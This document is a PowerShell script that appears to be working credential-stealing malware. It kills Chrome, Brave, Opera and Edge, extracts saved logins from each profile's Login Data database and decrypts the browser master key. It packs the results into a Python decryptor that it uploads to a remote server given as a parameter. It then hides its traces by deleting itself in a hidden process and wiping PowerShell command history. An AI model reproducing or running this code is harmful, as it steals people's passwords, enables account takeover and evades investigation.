function dcinfosnd {
    param(
        [Parameter(Mandatory = $true)] [String]$hq
    )

    $ErrorActionPreference = 'SilentlyContinue'
    $outputFilename = "browser_decrypt.py"
    $scriptPath = $MyInvocation.MyCommand.Path  

    Write-Host "Starting credential retrieval for Chrome, Brave, Opera and Edge - Python decryptor will be prepared and sent to $hq"
    Write-Host "======================================================================================"

    $script:allCredentials = @()
    $script:credentialsFound = $false

    function Process-Browser {
        param (
            [string]$browserName,
            [string]$userDataPath,
            [string]$localStatePath
        )
       
        try {
            Stop-Process -Name $browserName -ErrorAction SilentlyContinue
           
            Write-Host "Processing $browserName..."
           
            if (-not (Test-Path $userDataPath)) {
                Write-Host "$browserName data not found at $userDataPath"
                return
            }
           
            if (-not (Test-Path $localStatePath)) {
                Write-Host "$browserName Local State not found at $localStatePath"
                return
            }
           
            Add-Type -AssemblyName System.Security
           
            $query = "SELECT origin_url, username_value, password_value FROM logins WHERE blacklisted_by_user = 0"
           
            $secret = Get-Content -Raw -Path $localStatePath | ConvertFrom-Json
            $secretkey = $secret.os_crypt.encrypted_key
           
            $cipher = [Convert]::FromBase64String($secretkey)
           
            $masterKey = [Convert]::ToBase64String([System.Security.Cryptography.ProtectedData]::Unprotect(
                    $cipher[5..$cipher.length], $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser))
           
            if (-not ([System.Management.Automation.PSTypeName]'WinSQLite3').Type) {
                Add-Type @"
                    using System;
                    using System.Runtime.InteropServices;
                    public class WinSQLite3
                    {
                        const string dll = "winsqlite3";
                        [DllImport(dll, EntryPoint="sqlite3_open")]
                        public static extern IntPtr Open([MarshalAs(UnmanagedType.LPStr)] string filename, out IntPtr db);
                        [DllImport(dll, EntryPoint="sqlite3_prepare16_v2")]
                        public static extern IntPtr Prepare2(IntPtr db, [MarshalAs(UnmanagedType.LPWStr)] string sql, int numBytes, out IntPtr stmt, IntPtr pzTail);
                        [DllImport(dll, EntryPoint="sqlite3_step")]
                        public static extern IntPtr Step(IntPtr stmt);
                        [DllImport(dll, EntryPoint="sqlite3_column_text16")]
                        static extern IntPtr ColumnText16(IntPtr stmt, int index);
                        [DllImport(dll, EntryPoint="sqlite3_column_bytes")]
                        static extern int ColumnBytes(IntPtr stmt, int index);
                        [DllImport(dll, EntryPoint="sqlite3_column_blob")]
                        static extern IntPtr ColumnBlob(IntPtr stmt, int index);
                        public static string ColumnString(IntPtr stmt, int index)
                        {
                            return Marshal.PtrToStringUni(WinSQLite3.ColumnText16(stmt, index));
                        }
                        public static byte[] ColumnByteArray(IntPtr stmt, int index)
                        {
                            int length = ColumnBytes(stmt, index);
                            byte[] result = new byte[length];
                            if (length > 0)
                                Marshal.Copy(ColumnBlob(stmt, index), result, 0, length);
                            return result;
                        }
                        [DllImport(dll, EntryPoint="sqlite3_errmsg16")]
                        public static extern IntPtr Errmsg(IntPtr db);
                        public static string GetErrmsg(IntPtr db)
                        {
                            return Marshal.PtrToStringUni(Errmsg(db));
                        }
                    }
"@
            }
           
            $profiles = Get-ChildItem -Path $userDataPath | Where-Object { $_.Name -match "(Profile [0-9]|Default)" } | % { $_.FullName }
           
            foreach ($profile in $profiles) {
                $profileName = Split-Path $profile -Leaf
                $dbPath = Join-Path $profile "Login Data"
               
                if (-not (Test-Path $dbPath)) {
                    continue
                }
               
                $dbH = 0
                if ([WinSQLite3]::Open($dbPath, [ref] $dbH) -ne 0) {
                    Write-Host "Failed to open database: $dbPath"
                    continue
                }
               
                $stmt = 0
                if ([WinSQLite3]::Prepare2($dbH, $query, -1, [ref] $stmt, [System.IntPtr]0) -ne 0) {
                    Write-Host "Failed to prepare SQL query"
                    continue
                }
               
                while ([WinSQLite3]::Step($stmt) -eq 100) {
                    $url = [WinSQLite3]::ColumnString($stmt, 0)
                    $username = [WinSQLite3]::ColumnString($stmt, 1)
                    $encryptedPassword = [Convert]::ToBase64String([WinSQLite3]::ColumnByteArray($stmt, 2))
                   
                    $credential = @{
                        browser = $browserName
                        profile = $profileName
                        url = $url
                        username = $username
                        encryptedPassword = $encryptedPassword
                        key = $masterKey
                    }
                   
                    $script:allCredentials += $credential
                    $script:credentialsFound = $true
                   
                    Write-Host "$browserName ($profileName) - Found credentials:"
                    Write-Host "URL: $url"
                    Write-Host "Username: $username"
                    Write-Host "EncryptedPassword: $encryptedPassword"
                    Write-Host "Key: $masterKey"
                    Write-Host "---------------------------"
                }
            }
           
            Write-Host "Finished processing $browserName"
        }
        catch [Exception] {
            Write-Host "$browserName error: $($_.Exception.Message)"
        }
    }

    $chromePath = "$env:LOCALAPPDATA\Google\Chrome\User Data"
    $chromeLocalState = "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State"
    Process-Browser -browserName "chrome" -userDataPath $chromePath -localStatePath $chromeLocalState
   
    $bravePath = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
    $braveLocalState = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Local State"
    Process-Browser -browserName "brave" -userDataPath $bravePath -localStatePath $braveLocalState
   
    $operaPath = "$env:APPDATA\Opera Software\Opera Stable"
    $operaLocalState = "$env:APPDATA\Opera Software\Opera Stable\Local State"
    Process-Browser -browserName "opera" -userDataPath $operaPath -localStatePath $operaLocalState
   
    $edgePath = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
    $edgeLocalState = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Local State"
    Process-Browser -browserName "edge" -userDataPath $edgePath -localStatePath $edgeLocalState
   
    Write-Host "Debug information:"
    Write-Host "Credentials found: $script:credentialsFound"
    Write-Host "Number of credentials: $($script:allCredentials.Count)"
    Write-Host "Browsers found: $($script:allCredentials | ForEach-Object { $_.browser } | Sort-Object -Unique)"
    Write-Host "======================================================================================"

    if ($script:credentialsFound) {
        $pythonScript = @"
from Cryptodome.Cipher import AES
import base64
import sys
import json
def decrypt_password(key, encrypted_password):
    try:
        key = base64.b64decode(key)
        encrypted_bytes = base64.b64decode(encrypted_password)
       
        if len(encrypted_bytes) > 3 and (encrypted_bytes[:3] == b'v10' or encrypted_bytes[:3] == b'v20'):
            nonce = encrypted_bytes[3:15]
            ciphertext = encrypted_bytes[15:-16]
            tag = encrypted_bytes[-16:]
           
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            try:
                decrypted = cipher.decrypt_and_verify(ciphertext, tag)
                return decrypted.decode('utf-8')
            except ValueError as mac_error:
                if "MAC check failed" in str(mac_error):
                    for offset in range(1, 6):
                        try:
                            alt_nonce = encrypted_bytes[3:15+offset]
                            alt_ciphertext = encrypted_bytes[15+offset:-16]
                            alt_tag = encrypted_bytes[-16:]
                           
                            alt_cipher = AES.new(key, AES.MODE_GCM, nonce=alt_nonce)
                            decrypted = alt_cipher.decrypt_and_verify(alt_ciphertext, alt_tag)
                            return decrypted.decode('utf-8')
                        except:
                            pass
                return f"[Decryption Error: MAC verification failed]"
       
        else:
            try:
                nonce = encrypted_bytes[:12]
                ciphertext = encrypted_bytes[12:-16]
                tag = encrypted_bytes[-16:]
               
                cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
                decrypted = cipher.decrypt_and_verify(ciphertext, tag)
                return decrypted.decode('utf-8')
            except:
                pass
       
        return "[Decryption Error: Unknown format]"
   
    except Exception as e:
        return f"[Decryption Error: {str(e)}]"

credentials = [
"@

        foreach ($cred in $script:allCredentials) {
            $pythonScript += @"
    {
        "browser": "$($cred.browser)",
        "profile": "$($cred.profile)",
        "url": "$($cred.url)",
        "username": "$($cred.username)",
        "encrypted_password": "$($cred.encryptedPassword)",
        "key": "$($cred.key)"
    },
"@
        }

        $pythonScript += @"
]
print("Advanced Browser Password Decryption Tool")
print("=========================================")
success_count = 0
failure_count = 0
browser_profile_groups = {}
for cred in credentials:
    browser = cred["browser"]
    profile = cred["profile"]
    group_key = f"{browser} - {profile}"
   
    if group_key not in browser_profile_groups:
        browser_profile_groups[group_key] = []
   
    browser_profile_groups[group_key].append(cred)
for group_name, creds in browser_profile_groups.items():
    print(f"\n{group_name}:")
    print("-" * len(group_name) + "-")
   
    for cred in creds:
        url = cred["url"]
        username = cred["username"]
        encrypted_password = cred["encrypted_password"]
        key = cred["key"]
       
        decrypted_password = decrypt_password(key, encrypted_password)
       
        if decrypted_password.startswith("[Decryption Error:"):
            failure_count += 1
        else:
            success_count += 1
       
        print(f"URL: {url}")
        print(f"Username: {username}")
        print(f"Password: {decrypted_password}")
        print("---------------------------")
print(f"\nDecryption Summary:")
print(f"Successfully decrypted: {success_count}")
print(f"Failed to decrypt: {failure_count}")
print(f"Total credentials: {len(credentials)}")
"@

        try {
            $boundary = [guid]::NewGuid().ToString()
            $LF = "`r`n"
            $bodyLines = @(
                "--$boundary",
                "Content-Disposition: form-data; name=`"file`"; filename=`"$outputFilename`"",
                "Content-Type: text/plain$LF",
                $pythonScript,
                "--$boundary--$LF"
            ) -join $LF
           
            $bodyBytes = [System.Text.Encoding]::UTF8.GetBytes($bodyLines)
           
            $result = Invoke-RestMethod -Uri $hq -Method Post -ContentType "multipart/form-data; boundary=$boundary" -Body $bodyBytes -TimeoutSec 30
           
            Write-Host "Decryptor script successfully sent to $hq as $outputFilename" -ForegroundColor Green
            Write-Host "Total credentials extracted: $($script:allCredentials.Count)"
        }
        catch {
            Write-Host "Error sending decryptor: $($_.Exception.Message)" -ForegroundColor Yellow
           
            try {
                $pythonScript | Out-File -FilePath $outputFilename -Encoding utf8 -Force
                Write-Host "Sending failed, Python decryption script saved locally at: $outputFilename" -ForegroundColor Yellow
                Write-Host "To use it, install required package: pip install pycryptodomex"
                Write-Host "Then run: python $outputFilename"
            }
            catch {
                Write-Host "Error creating local Python script: $($_.Exception.Message)" -ForegroundColor Red
            }
        }
    }
    else {
        Write-Host "No credentials found. Cannot create decryption script."
        Write-Host "Check if browsers are installed and contain saved passwords."
    }

    Start-Sleep -Milliseconds 1200

    if (Test-Path $outputFilename -PathType Leaf) {
        try {
            Remove-Item $outputFilename -Force -ErrorAction SilentlyContinue
            Write-Host "[Cleanup] Removed temporary file: $outputFilename" -ForegroundColor DarkGray
        }
        catch { }
    }

    if ($scriptPath -and (Test-Path $scriptPath -PathType Leaf)) {
        try {
            $deleteCmd = "Start-Sleep -Seconds 3; Remove-Item '$scriptPath' -Force -ErrorAction SilentlyContinue"
            Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -Command `"$deleteCmd`"" -WindowStyle Hidden -NoNewWindow
            Write-Host "[Cleanup] Scheduled self-deletion of this script." -ForegroundColor DarkGray
        }
        catch { }
    }

    try {
        Clear-History -ErrorAction SilentlyContinue
        $historyPath = (Get-PSReadlineOption).HistorySavePath
        if ($historyPath -and (Test-Path $historyPath)) {
            Remove-Item $historyPath -Force -ErrorAction SilentlyContinue
        }
    }
    catch { }

    $pythonScript = $null
    $script:allCredentials = $null
    [GC]::Collect()
    [GC]::WaitForPendingFinalizers()

    Write-Host "Operation finished. Traces minimized." -ForegroundColor DarkGray
    Write-Host "======================================================================================"
}